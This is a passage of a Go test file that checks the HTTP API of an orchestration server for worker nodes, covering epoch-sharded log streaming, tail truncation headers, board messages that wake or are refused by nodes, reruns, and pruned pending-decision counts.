	const runID = "run-050c-badoutput"

	backend.runs[runID] = &run.GetRunStateResp{
		RunID:     runID,
		Namespace: "default",
		Status:    run.RunStatusSucceeded,
		Nodes: []run.NodeRunSummary{{
			Address:          "worker.build",
			CanonicalAddress: "worker.build",
			Kind:             "worker",
			Status:           run.StatusSucceeded,
			AfterSteps: []run.AfterStepRecord{{
				Index:   0,
				Address: "action.tool.broken",
				Kind:    "action",
				Status:  run.StatusSucceeded,
				Output:  &run.WireValue{TypeJSON: json.RawMessage(`"{not-a-cty-type"`)},
			}},
		}},
	}
	backend.nodes[runID+"\x00worker.build"] = &run.GetNodeStateResp{
		RunID:    runID,
		NodeAddr: "worker.build",
		Status:   run.StatusSucceeded,
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	status, body := getNodeDetailJSON(t, ts, runID, "worker.build", "")
	require.Equal(t, http.StatusOK, status, string(body))

	var detail struct {
		AfterSteps []struct {
			Address string          `json:"address"`
			Output  json.RawMessage `json:"output"`
		} `json:"after_steps"`
	}
	require.NoError(t, json.Unmarshal(body, &detail))
	require.Len(t, detail.AfterSteps, 1)
	assert.Equal(t, "action.tool.broken", detail.AfterSteps[0].Address)
	assert.Empty(t, detail.AfterSteps[0].Output, "undecodable output must be omitted, got: %s", string(body))
}

func newBoardTestServer(t *testing.T, runStatus run.RunStatus, manualPaused bool) (*server.Server, *memBackend, blob.Store) {
	t.Helper()
	srv, backend, store := newTestServer(t, nil)
	backend.runs["run-board"] = &run.GetRunStateResp{
		RunID:        "run-board",
		Namespace:    "default",
		Status:       runStatus,
		ManualPaused: manualPaused,
	}
	backend.runSummaries["run-board"] = run.RunSummary{
		RunID:     "run-board",
		Namespace: "default",
		Status:    runStatus,
	}
	return srv, backend, store
}

func newBoardTestServerWithStore(t *testing.T, runStatus run.RunStatus, manualPaused bool, wrap func(blob.Store) blob.Store) (*server.Server, *memBackend, blob.Store) {
	t.Helper()
	var wrapped blob.Store
	srv, backend, store := newTestServer(t, func(cfg *server.Config) {
		if wrap != nil {
			wrapped = wrap(cfg.BlobStore)
			cfg.BlobStore = wrapped
		}
	})
	if wrapped != nil {
		store = wrapped
	}
	backend.runs["run-board"] = &run.GetRunStateResp{
		RunID:        "run-board",
		Namespace:    "default",
		Status:       runStatus,
		ManualPaused: manualPaused,
	}
	backend.runSummaries["run-board"] = run.RunSummary{
		RunID:     "run-board",
		Namespace: "default",
		Status:    runStatus,
	}
	return srv, backend, store
}

func putBoardNode(backend *memBackend, nodeAddr string, status run.NodeStatus, epoch uint64, cards ...run.DecisionCard) *run.GetNodeStateResp {
	detail := &run.GetNodeStateResp{
		RunID:         "run-board",
		NodeAddr:      nodeAddr,
		CurrentEpoch:  epoch,
		Status:        status,
		DecisionCards: cards,
	}
	backend.nodes["run-board\x00"+nodeAddr] = detail
	if st, ok := backend.runs["run-board"]; ok {
		found := false
		for _, s := range st.Nodes {
			if s.CanonicalAddress == nodeAddr || s.Address == nodeAddr {
				found = true
			}
		}
		if !found {
			st.Nodes = append(st.Nodes, run.NodeRunSummary{
				Address:          nodeAddr,
				CanonicalAddress: nodeAddr,
				Kind:             "worker",
				Status:           status,
				CurrentEpoch:     epoch,
			})
		}
	}
	return detail
}

func newBoardRequest(t *testing.T, ts *httptest.Server, method, path, body string) *http.Request {
	t.Helper()
	var reader io.Reader
	if body != "" {
		reader = strings.NewReader(body)
	}
	req, err := http.NewRequest(method, ts.URL+path, reader)
	require.NoError(t, err)
	req.Header.Set("Authorization", "Bearer test-secret-token-123")
	if body != "" {
		req.Header.Set("Content-Type", "application/json")
	}
	return req
}

func doBoardRequest(t *testing.T, ts *httptest.Server, method, path, body string) (*http.Response, []byte) {
	t.Helper()
	req := newBoardRequest(t, ts, method, path, body)
	resp, err := http.DefaultClient.Do(req)
	require.NoError(t, err)
	raw, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	require.NoError(t, resp.Body.Close())
	return resp, raw
}

func TestGetNodeLogsConcatenatesAcrossEpochsWithout404(t *testing.T) {
	srv, backend, store := newBoardTestServer(t, run.RunStatusRunning, false)
	putBoardNode(backend, "worker.a", run.StatusRunning, 2)
	ctx := context.Background()

	_, err := store.Put(ctx, runner.NodeLogBlobKey("run-board", "worker.a", 1), strings.NewReader(`{"kind":"assistant_message","text":"e1-first"}`+"\n"+`{"kind":"assistant_message","text":"e1-second"}`+"\n"), "")
	require.NoError(t, err)

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	// epoch-2 shard is still unarchived: the seamless view must not 404.
	resp, raw := doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Equal(t, "application/x-ndjson; charset=utf-8", resp.Header.Get("Content-Type"))
	assert.Equal(t, "nosniff", resp.Header.Get("X-Content-Type-Options"))
	lines := nonEmptyLines(string(raw))
	require.Len(t, lines, 2, string(raw))
	assert.Contains(t, lines[0], "e1-first")
	assert.Contains(t, lines[1], "e1-second")

	_, err = store.Put(ctx, runner.NodeLogBlobKey("run-board", "worker.a", 2), strings.NewReader(`{"kind":"assistant_message","text":"e2-first"}`+"\n"), "")
	require.NoError(t, err)

	resp, raw = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	lines = nonEmptyLines(string(raw))
	require.Len(t, lines, 3, string(raw))
	assert.Contains(t, lines[0], "e1-first")
	assert.Contains(t, lines[1], "e1-second")
	assert.Contains(t, lines[2], "e2-first")

	// Explicit ?epoch= keeps single-shard semantics.
	resp, raw = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs?epoch=2", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	lines = nonEmptyLines(string(raw))
	require.Len(t, lines, 1, string(raw))
	assert.Contains(t, lines[0], "e2-first")

	// A missing shard under an explicit epoch still 404s.
	resp, _ = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs?epoch=9", "")
	assert.Equal(t, http.StatusNotFound, resp.StatusCode)

	// Unknown node still 404s.
	resp, _ = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.missing/logs", "")
	assert.Equal(t, http.StatusNotFound, resp.StatusCode)

	// Unknown run still 404s.
	resp, _ = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-missing/nodes/worker.a/logs", "")
	assert.Equal(t, http.StatusNotFound, resp.StatusCode)
}

func TestGetNodeLogsTailLinesTruncatesAndSetsHeader(t *testing.T) {
	srv, backend, store := newBoardTestServer(t, run.RunStatusRunning, false)
	putBoardNode(backend, "worker.a", run.StatusRunning, 3)
	ctx := context.Background()
	for epoch := uint64(1); epoch <= 3; epoch++ {
		line := fmt.Sprintf(`{"kind":"assistant_message","text":"e%d"}`+"\n", epoch)
		_, err := store.Put(ctx, runner.NodeLogBlobKey("run-board", "worker.a", epoch), strings.NewReader(line), "")
		require.NoError(t, err)
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, raw := doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs?tail_lines=2", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Equal(t, "true", resp.Header.Get("X-Sofa-Logs-Truncated"))
	lines := nonEmptyLines(string(raw))
	require.Len(t, lines, 2, string(raw))
	assert.Contains(t, lines[0], `"e2"`)
	assert.Contains(t, lines[1], `"e3"`)

	// Requesting more lines than archived must not claim truncation.
	resp, raw = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs?tail_lines=10", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Empty(t, resp.Header.Get("X-Sofa-Logs-Truncated"))
	assert.Len(t, nonEmptyLines(string(raw)), 3)
}

func TestPostBoardMessageRoutesAndAutoWake(t *testing.T) {
	srv, backend, _ := newBoardTestServer(t, run.RunStatusWaitingHuman, false)
	waiting := putBoardNode(backend, "worker.a", run.StatusWaitingHuman, 1, run.DecisionCard{
		CardID:   "card-1",
		RunID:    "run-board",
		NodeAddr: "worker.a",
		Epoch:    1,
		Kind:     run.DecisionKindRequestDecision,
		Status:   run.DecisionStatusPending,
		Question: "Pick DB?",
		Options:  []string{"postgres", "sqlite"},
	})
	failed := putBoardNode(backend, "worker.b", run.StatusFailed, 1)
	paused := putBoardNode(backend, "worker.c", run.StatusRunning, 1)

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, raw := doBoardRequest(t, ts, http.MethodPost, "/api/v1/runs/run-board/nodes/worker.a/messages", `{"message":"please use postgres"}`)
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	require.Len(t, backend.interjectCalls, 1)
	assert.Equal(t, "please use postgres", backend.interjectCalls[0].Message)
	assert.False(t, backend.interjectCalls[0].RunPaused)
	assert.Equal(t, run.StatusQueuedSlot, waiting.Status)
	assert.Equal(t, uint64(2), waiting.CurrentEpoch)
	assert.Equal(t, run.RunStatusRunning, backend.runs["run-board"].Status)
	assert.Equal(t, run.RunStatusRunning, backend.runSummaries["run-board"].Status)
	require.Len(t, waiting.Conversation, 1)
	assert.Equal(t, session.ConversationKindHumanMessage, waiting.Conversation[0].Kind)
	assert.Equal(t, 1, waiting.PendingUnrepliedHumanCount)

	// The legacy /diary-messages alias shares the same handler and wakes a FAILED node.
	resp, raw = doBoardRequest(t, ts, http.MethodPost, "/api/v1/runs/run-board/nodes/worker.b/diary-messages", `{"message":"resume please","wait_for_confirmation":true}`)
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	require.Len(t, backend.interjectCalls, 2)
	assert.True(t, backend.interjectCalls[1].WaitForConfirmation)
	assert.Equal(t, run.StatusQueuedSlot, failed.Status)
	assert.Equal(t, uint64(2), failed.CurrentEpoch)

	// RunPaused is derived from RunState.ManualPaused, never from the client payload.
	backend.runs["run-board"].ManualPaused = true
	resp, raw = doBoardRequest(t, ts, http.MethodPost, "/api/v1/runs/run-board/nodes/worker.c/messages", `{"message":"audit only","run_paused":false}`)
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	require.Len(t, backend.interjectCalls, 3)
	assert.True(t, backend.interjectCalls[2].RunPaused)
	assert.Equal(t, run.StatusRunning, paused.Status, "a manually paused run must never wake the node")
	assert.Equal(t, uint64(1), paused.CurrentEpoch)
}

func TestPostBoardMessageRejectsSucceededAndTrap(t *testing.T) {
	srv, backend, _ := newBoardTestServer(t, run.RunStatusSucceeded, false)
	succeeded := putBoardNode(backend, "worker.done", run.StatusSucceeded, 3)
	trapHuman := putBoardNode(backend, "worker.trap", run.StatusWaitingHuman, 2, run.DecisionCard{
		CardID:   "card-trap",
		RunID:    "run-board",
		NodeAddr: "worker.trap",
		Epoch:    2,
		Kind:     run.DecisionKindTrapHuman,
		Status:   run.DecisionStatusPending,
		Question: "Approve the release?",
	})
	trapPR := putBoardNode(backend, "worker.pr", run.StatusWaitingHuman, 2, run.DecisionCard{
		CardID:   "card-pr",
		RunID:    "run-board",
		NodeAddr: "worker.pr",
		Epoch:    2,
		Kind:     run.DecisionKindTrapPRClosed,
		Status:   run.DecisionStatusPending,
		Question: "PR was closed",
	})

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	beforeSucceeded := mustJSON(t, succeeded)
	beforeTrapHuman := mustJSON(t, trapHuman)
	beforeTrapPR := mustJSON(t, trapPR)

	for _, tc := range []struct {
		name string
		addr string
		want string
	}{
		{name: "succeeded", addr: "worker.done", want: "SUCCEEDED"},
		{name: "trap_human", addr: "worker.trap", want: "trap_human"},
		{name: "trap_pr_closed", addr: "worker.pr", want: "trap_pr_closed"},
	} {
		resp, raw := doBoardRequest(t, ts, http.MethodPost, "/api/v1/runs/run-board/nodes/"+tc.addr+"/messages", `{"message":"hello?"}`)
		require.Equal(t, http.StatusConflict, resp.StatusCode, "%s: %s", tc.name, string(raw))
		assert.Contains(t, string(raw), tc.want)
	}
	assert.Empty(t, backend.interjectCalls, "rejected board messages must never reach the node queue")
	assert.Equal(t, beforeSucceeded, mustJSON(t, succeeded))
	assert.Equal(t, beforeTrapHuman, mustJSON(t, trapHuman))
	assert.Equal(t, beforeTrapPR, mustJSON(t, trapPR))
}

func TestRerunNodeClearConversationPassthrough(t *testing.T) {
	srv, backend, _ := newBoardTestServer(t, run.RunStatusRunning, false)
	detail := putBoardNode(backend, "worker.a", run.StatusRunning, 1)
	detail.Conversation = []session.ConversationEntry{{
		ID:          "conv-1",
		TimelineSeq: 1,
		Epoch:       1,
		Kind:        session.ConversationKindHumanMessage,
		Text:        "old context",
	}}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, raw := doBoardRequest(t, ts, http.MethodPost, "/api/v1/runs/run-board/nodes/worker.a/rerun", `{"reason":"重来","clear_conversation":true}`)
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	require.Len(t, backend.rerunCalls, 1)
	assert.Equal(t, "重来", backend.rerunCalls[0].Reason)
	assert.True(t, backend.rerunCalls[0].ClearConversation)
	require.Len(t, detail.Conversation, 2)
	assert.True(t, detail.Conversation[0].Archived)
	assert.Equal(t, session.ConversationKindRerunDivider, detail.Conversation[1].Kind)
}

// boardStoreProbe wraps a blob.Store so tests can observe shard access order and block the
// handler between shards. A buffered-then-written implementation would close the epoch-2 gate
// before the client ever reads the epoch-1 bytes, so the gate is only released by the test.
type boardStoreProbe struct {
	blob.Store
	mu       sync.Mutex
	gets     []uint64
	openGate chan struct{} // closed by the test once the first shard reached the client
	gateOnce sync.Once
	blockOn  uint64
}

func (p *boardStoreProbe) Get(ctx context.Context, key, expectedSHA256 string) (io.ReadCloser, blob.ObjectMeta, error) {
	if epoch, ok := parseLogShardEpoch(key); ok {
		p.mu.Lock()
		p.gets = append(p.gets, epoch)
		p.mu.Unlock()
		if epoch == p.blockOn {
			<-p.openGate
		}
	}
	return p.Store.Get(ctx, key, expectedSHA256)
}

func (p *boardStoreProbe) GetCalls() []uint64 {
	p.mu.Lock()
	defer p.mu.Unlock()
	return append([]uint64(nil), p.gets...)
}

func parseLogShardEpoch(key string) (uint64, bool) {
	idx := strings.LastIndex(key, "/e")
	if idx < 0 {
		return 0, false
	}
	rest := strings.TrimSuffix(key[idx+len("/e"):], ".jsonl")
	epoch, err := strconv.ParseUint(rest, 10, 64)
	if err != nil {
		return 0, false
	}
	return epoch, true
}

func TestGetNodeLogsStreamsShardsInEpochOrder(t *testing.T) {
	probe := &boardStoreProbe{openGate: make(chan struct{}), blockOn: 2}
	srv, backend, store := newBoardTestServerWithStore(t, run.RunStatusRunning, false, func(s blob.Store) blob.Store {
		probe.Store = s
		return probe
	})
	putBoardNode(backend, "worker.a", run.StatusRunning, 2)
	ctx := context.Background()
	_, err := store.Put(ctx, runner.NodeLogBlobKey("run-board", "worker.a", 1), strings.NewReader(`{"epoch":1}`+"\n"), "")
	require.NoError(t, err)
	_, err = store.Put(ctx, runner.NodeLogBlobKey("run-board", "worker.a", 2), strings.NewReader(`{"epoch":2}`+"\n"), "")
	require.NoError(t, err)

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	req := newBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs", "")

	type firstLine struct {
		line   string
		err    error
		resp   *http.Response
		reader *bufio.Reader
	}
	first := make(chan firstLine, 1)
	go func() {
		resp, doErr := http.DefaultClient.Do(req)
		if doErr != nil {
			first <- firstLine{err: doErr}
			return
		}
		reader := bufio.NewReader(resp.Body)
		line, readErr := reader.ReadString('\n')
		first <- firstLine{line: line, err: readErr, resp: resp, reader: reader}
	}()

	select {
	case got := <-first:
		require.NoError(t, got.err)
		assert.Contains(t, got.line, `"epoch":1`, "the first shard must reach the client before later shards are read")
		probe.gateOnce.Do(func() { close(probe.openGate) })
		rest, readErr := io.ReadAll(got.reader)
		require.NoError(t, readErr)
		_ = got.resp.Body.Close()
		assert.Contains(t, string(rest), `"epoch":2`)
	case <-time.After(5 * time.Second):
		probe.gateOnce.Do(func() { close(probe.openGate) })
		t.Fatal("response body did not start streaming before the later shard was opened")
	}

	assert.Equal(t, []uint64{1, 2}, probe.GetCalls())
}

func TestGetNodeLogsSkipsMissingShardsAndGuardsNewlines(t *testing.T) {
	srv, backend, store := newBoardTestServer(t, run.RunStatusRunning, false)
	putBoardNode(backend, "worker.a", run.StatusRunning, 3)
	ctx := context.Background()

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	// An existing node whose shards are all unarchived answers 200 with an empty NDJSON body.
	resp, raw := doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Empty(t, raw)
	assert.Equal(t, "application/x-ndjson; charset=utf-8", resp.Header.Get("Content-Type"))
	assert.Empty(t, resp.Header.Get("X-Sofa-Logs-Truncated"))

	// A shard without a trailing newline must not glue the next epoch's first line onto it.
	_, err := store.Put(ctx, runner.NodeLogBlobKey("run-board", "worker.a", 1), strings.NewReader(`{"epoch":1}`), "")
	require.NoError(t, err)
	_, err = store.Put(ctx, runner.NodeLogBlobKey("run-board", "worker.a", 3), strings.NewReader(`{"epoch":3}`+"\n"), "")
	require.NoError(t, err)

	resp, raw = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	lines := nonEmptyLines(string(raw))
	require.Len(t, lines, 2, string(raw))
	for _, line := range lines {
		var probe map[string]any
		require.NoError(t, json.Unmarshal([]byte(line), &probe), "line %q must be independently parseable", line)
	}
	assert.JSONEq(t, `{"epoch":1}`, lines[0])
	assert.JSONEq(t, `{"epoch":3}`, lines[1])
}

func TestGetNodeLogsTailLinesStopsOlderReadsAndScopesTruncation(t *testing.T) {
	probe := &boardStoreProbe{openGate: make(chan struct{})}
	srv, backend, inner := newBoardTestServerWithStore(t, run.RunStatusRunning, false, func(s blob.Store) blob.Store {
		probe.Store = s
		return probe
	})
	putBoardNode(backend, "worker.a", run.StatusRunning, 5)
	ctx := context.Background()
	for epoch := uint64(1); epoch <= 5; epoch++ {
		line := fmt.Sprintf(`{"epoch":%d}`+"\n", epoch)
		_, err := inner.Put(ctx, runner.NodeLogBlobKey("run-board", "worker.a", epoch), strings.NewReader(line), "")
		require.NoError(t, err)
	}

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, raw := doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs?tail_lines=2", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Equal(t, "true", resp.Header.Get("X-Sofa-Logs-Truncated"))
	lines := nonEmptyLines(string(raw))
	require.Len(t, lines, 2, string(raw))
	assert.JSONEq(t, `{"epoch":4}`, lines[0])
	assert.JSONEq(t, `{"epoch":5}`, lines[1])
	assert.Equal(t, []uint64{5, 4}, probe.GetCalls(), "tail mode must never read older archived shards")

	// Exact fit: epoch 2 holds exactly K records and epoch 1 was never archived, so nothing is
	// omitted and the truncation header must stay absent.
	srv2, backend2, store2 := newBoardTestServer(t, run.RunStatusRunning, false)
	putBoardNode(backend2, "worker.b", run.StatusRunning, 2)
	_, err := store2.Put(ctx, runner.NodeLogBlobKey("run-board", "worker.b", 2), strings.NewReader(`{"epoch":2,"n":1}`+"\n"+`{"epoch":2,"n":2}`+"\n"), "")
	require.NoError(t, err)

	ts2 := httptest.NewServer(srv2.PublicHandler())
	defer ts2.Close()

	resp, raw = doBoardRequest(t, ts2, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.b/logs?tail_lines=2", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Empty(t, resp.Header.Get("X-Sofa-Logs-Truncated"), "an exact-fit window with no older records omits nothing")
	lines = nonEmptyLines(string(raw))
	require.Len(t, lines, 2, string(raw))
	assert.JSONEq(t, `{"epoch":2,"n":1}`, lines[0])
	assert.JSONEq(t, `{"epoch":2,"n":2}`, lines[1])

	// As soon as an older shard really holds records the exact-fit window is a truncation.
	_, err = store2.Put(ctx, runner.NodeLogBlobKey("run-board", "worker.b", 1), strings.NewReader(`{"epoch":1}`+"\n"), "")
	require.NoError(t, err)

	resp, raw = doBoardRequest(t, ts2, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.b/logs?tail_lines=2", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Equal(t, "true", resp.Header.Get("X-Sofa-Logs-Truncated"))
	assert.Len(t, nonEmptyLines(string(raw)), 2)
}

func TestGetNodeLogsRejectsNonPositiveTailLines(t *testing.T) {
	srv, backend, _ := newBoardTestServer(t, run.RunStatusRunning, false)
	putBoardNode(backend, "worker.a", run.StatusRunning, 1)

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	for _, query := range []string{"tail_lines=0", "tail_lines=-2", "tail_lines=abc"} {
		resp, raw := doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/logs?"+query, "")
		assert.Equal(t, http.StatusBadRequest, resp.StatusCode, "%s: %s", query, string(raw))
	}
}

func TestListBoardMessagesRouteContract(t *testing.T) {
	srv, backend, _ := newBoardTestServer(t, run.RunStatusWaitingHuman, false)
	populated := putBoardNode(backend, "worker.a", run.StatusWaitingHuman, 2)
	populated.Conversation = []session.ConversationEntry{
		{ID: "c1", TimelineSeq: 1, Epoch: 1, Kind: session.ConversationKindHumanMessage, Text: "hi"},
		{ID: "c2", TimelineSeq: 2, Epoch: 1, Kind: session.ConversationKindAgentReply, Text: "done"},
	}
	populated.PendingUnrepliedHumanCount = 1
	putBoardNode(backend, "worker.empty", run.StatusRunning, 1)

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, raw := doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/messages", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	var board struct {
		Conversation               []session.ConversationEntry `json:"conversation"`
		PendingUnrepliedHumanCount int                         `json:"pending_unreplied_human_count"`
	}
	require.NoError(t, json.Unmarshal(raw, &board))
	require.Len(t, board.Conversation, 2)
	assert.Equal(t, "hi", board.Conversation[0].Text)
	assert.Equal(t, 1, board.PendingUnrepliedHumanCount)

	// An empty conversation is a JSON array, never null (the field is required).
	resp, raw = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.empty/messages", "")
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))
	assert.Contains(t, string(raw), `"conversation":[]`)
	assert.NotContains(t, string(raw), `"conversation":null`)

	// Unknown node is 404 (the run summary has no such node).
	resp, _ = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.missing/messages", "")
	assert.Equal(t, http.StatusNotFound, resp.StatusCode)

	// Unknown run is 404.
	resp, _ = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-missing/nodes/worker.a/messages", "")
	assert.Equal(t, http.StatusNotFound, resp.StatusCode)

	// Unavailable node state is 503, not 500.
	backend.nodeStateErr["worker.a"] = fmt.Errorf("actor host unreachable: dapr sidecar not ready")
	resp, raw = doBoardRequest(t, ts, http.MethodGet, "/api/v1/runs/run-board/nodes/worker.a/messages", "")
	assert.Equal(t, http.StatusServiceUnavailable, resp.StatusCode, string(raw))
	assert.Contains(t, string(raw), "unavailable")
}

func TestBoardMessageTransportRefusalsMapToConflict(t *testing.T) {
	const transportShape = "rpc error: code = Unknown desc = %s"

	for _, tc := range []struct {
		name     string
		status   run.NodeStatus
		card     *run.DecisionCard
		sentinel string
		want     string
	}{
		{name: "succeeded", status: run.StatusSucceeded, sentinel: run.ErrInvalidState.Error(), want: "SUCCEEDED"},
		{
			name:     "trap_human",
			status:   run.StatusWaitingHuman,
			card:     &run.DecisionCard{Kind: run.DecisionKindTrapHuman},
			sentinel: run.ErrInvalidDecision.Error(),
			want:     "trap_human",
		},
		{
			name:     "trap_pr_closed",
			status:   run.StatusWaitingHuman,
			card:     &run.DecisionCard{Kind: run.DecisionKindTrapPRClosed},
			sentinel: run.ErrInvalidDecision.Error(),
			want:     "trap_pr_closed",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			srv, backend, _ := newBoardTestServer(t, run.RunStatusRunning, false)
			putBoardNode(backend, "worker.a", tc.status, 2)
			// A Dapr gRPC failure preserves only the message text, never the sentinel identity.
			backend.boardInterjectErr["worker.a"] = fmt.Errorf(
				transportShape, fmt.Sprintf("%s: pending %s card rejected for node worker.a", tc.sentinel, tc.name),
			)

			ts := httptest.NewServer(srv.PublicHandler())
			defer ts.Close()

			for _, path := range []string{
				"/api/v1/runs/run-board/nodes/worker.a/messages",
				"/api/v1/runs/run-board/nodes/worker.a/diary-messages",
			} {
				resp, raw := doBoardRequest(t, ts, http.MethodPost, path, `{"message":"hello?"}`)
				assert.Equal(t, http.StatusConflict, resp.StatusCode, "%s: %s", path, string(raw))
				assert.Contains(t, string(raw), tc.sentinel, "%s: readable refusal reason expected", path)
			}
			assert.Empty(t, backend.interjectCalls)
		})
	}
}

func nonEmptyLines(s string) []string {
	var out []string
	for _, line := range strings.Split(s, "\n") {
		if strings.TrimSpace(line) != "" {
			out = append(out, line)
		}
	}
	return out
}

func mustJSON(t *testing.T, v any) string {
	t.Helper()
	raw, err := json.Marshal(v)
	require.NoError(t, err)
	return string(raw)
}

// --- 076b Story 1: pruned decision listing & count_only ---------------------

func seedDecisionRun(backend *memBackend, runID string, status run.RunStatus, cards ...run.DecisionCard) {
	backend.runs[runID] = &run.GetRunStateResp{RunID: runID, Namespace: "default", Status: status}
	backend.runSummaries[runID] = run.RunSummary{RunID: runID, Namespace: "default", Status: status}
	if len(cards) > 0 {
		backend.decisionCards[runID] = cards
	}
}

func pendingBadgeCard(runID, cardID string) run.DecisionCard {
	return run.DecisionCard{
		CardID:   cardID,
		RunID:    runID,
		NodeAddr: "worker.a",
		Kind:     run.DecisionKindRequestDecision,
		Status:   run.DecisionStatusPending,
	}
}

func authJSONRequest(t *testing.T, ts *httptest.Server, path string) *http.Request {
	t.Helper()
	req, err := http.NewRequest(http.MethodGet, ts.URL+path, nil)
	require.NoError(t, err)
	req.Header.Set("Authorization", "Bearer test-secret-token-123")
	return req
}

func TestListDecisionsPrunesInactiveRunsAndCountOnly(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	for i := 0; i < 5; i++ {
		id := fmt.Sprintf("run-succeeded-%d", i)
		seedDecisionRun(backend, id, run.RunStatusSucceeded, pendingBadgeCard(id, "card-"+id))
	}
	for i := 0; i < 3; i++ {
		id := fmt.Sprintf("run-failed-%d", i)
		seedDecisionRun(backend, id, run.RunStatusFailed, pendingBadgeCard(id, "card-"+id))
	}
	seedDecisionRun(backend, "run-active", run.RunStatusWaitingHuman, pendingBadgeCard("run-active", "card-active"))

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?status=PENDING&count_only=true"))
	require.NoError(t, err)
	raw, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))

	assert.Equal(t, `{"count":1}`, strings.TrimSpace(string(raw)), "count_only must serialize only the count")

	require.Len(t, backend.decisionRunIDs, 1, "only the active run may be queried: %v", backend.decisionRunIDs)
	assert.Equal(t, "run-active", backend.decisionRunIDs[0])
	require.Len(t, backend.decisionCalls, 1)
	assert.Equal(t, run.DecisionStatusPending, backend.decisionCalls[0].Status, "status filter must reach the actor")
}

func TestListDecisionsCountOnlyKeepsRunScopedErrorSemantics(t *testing.T) {
	srv, _, _ := newTestServer(t, nil)
	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?run_id=missing&count_only=true"))
	require.NoError(t, err)
	raw, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()

	assert.Equal(t, http.StatusNotFound, resp.StatusCode, string(raw))
	assert.NotContains(t, strings.TrimSpace(string(raw)), `"count":0`, "a run-scoped failure must not look like an empty badge")
}

func TestListDecisionsWithoutRunIDKeepsFullListForNonPendingStatus(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	seedDecisionRun(backend, "run-succeeded", run.RunStatusSucceeded)
	seedDecisionRun(backend, "run-failed", run.RunStatusFailed)
	seedDecisionRun(backend, "run-active", run.RunStatusRunning)

	ts := httptest.NewServer(srv.PublicHandler())
	defer ts.Close()

	resp, err := http.DefaultClient.Do(authJSONRequest(t, ts, "/api/v1/decisions?status=ANSWERED"))
	require.NoError(t, err)
	raw, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	_ = resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode, string(raw))

	assert.ElementsMatch(t,
		[]string{"run-succeeded", "run-failed", "run-active"},
		backend.decisionRunIDs,
		"a non-PENDING unscoped listing still queries every non-DELETED run",
	)
}

// --- 076b Story 2: self-contained node detail & digest cache ----------------

func TestGetNodeMergesHostTrapCardIntoDecisionCards(t *testing.T) {
	srv, backend, _ := newTestServer(t, nil)
	backend.runs["run-merge"] = &run.GetRunStateResp{
		RunID:     "run-merge",
		Namespace: "default",
		Status:    run.RunStatusWaitingHuman,
		Nodes: []run.NodeRunSummary{
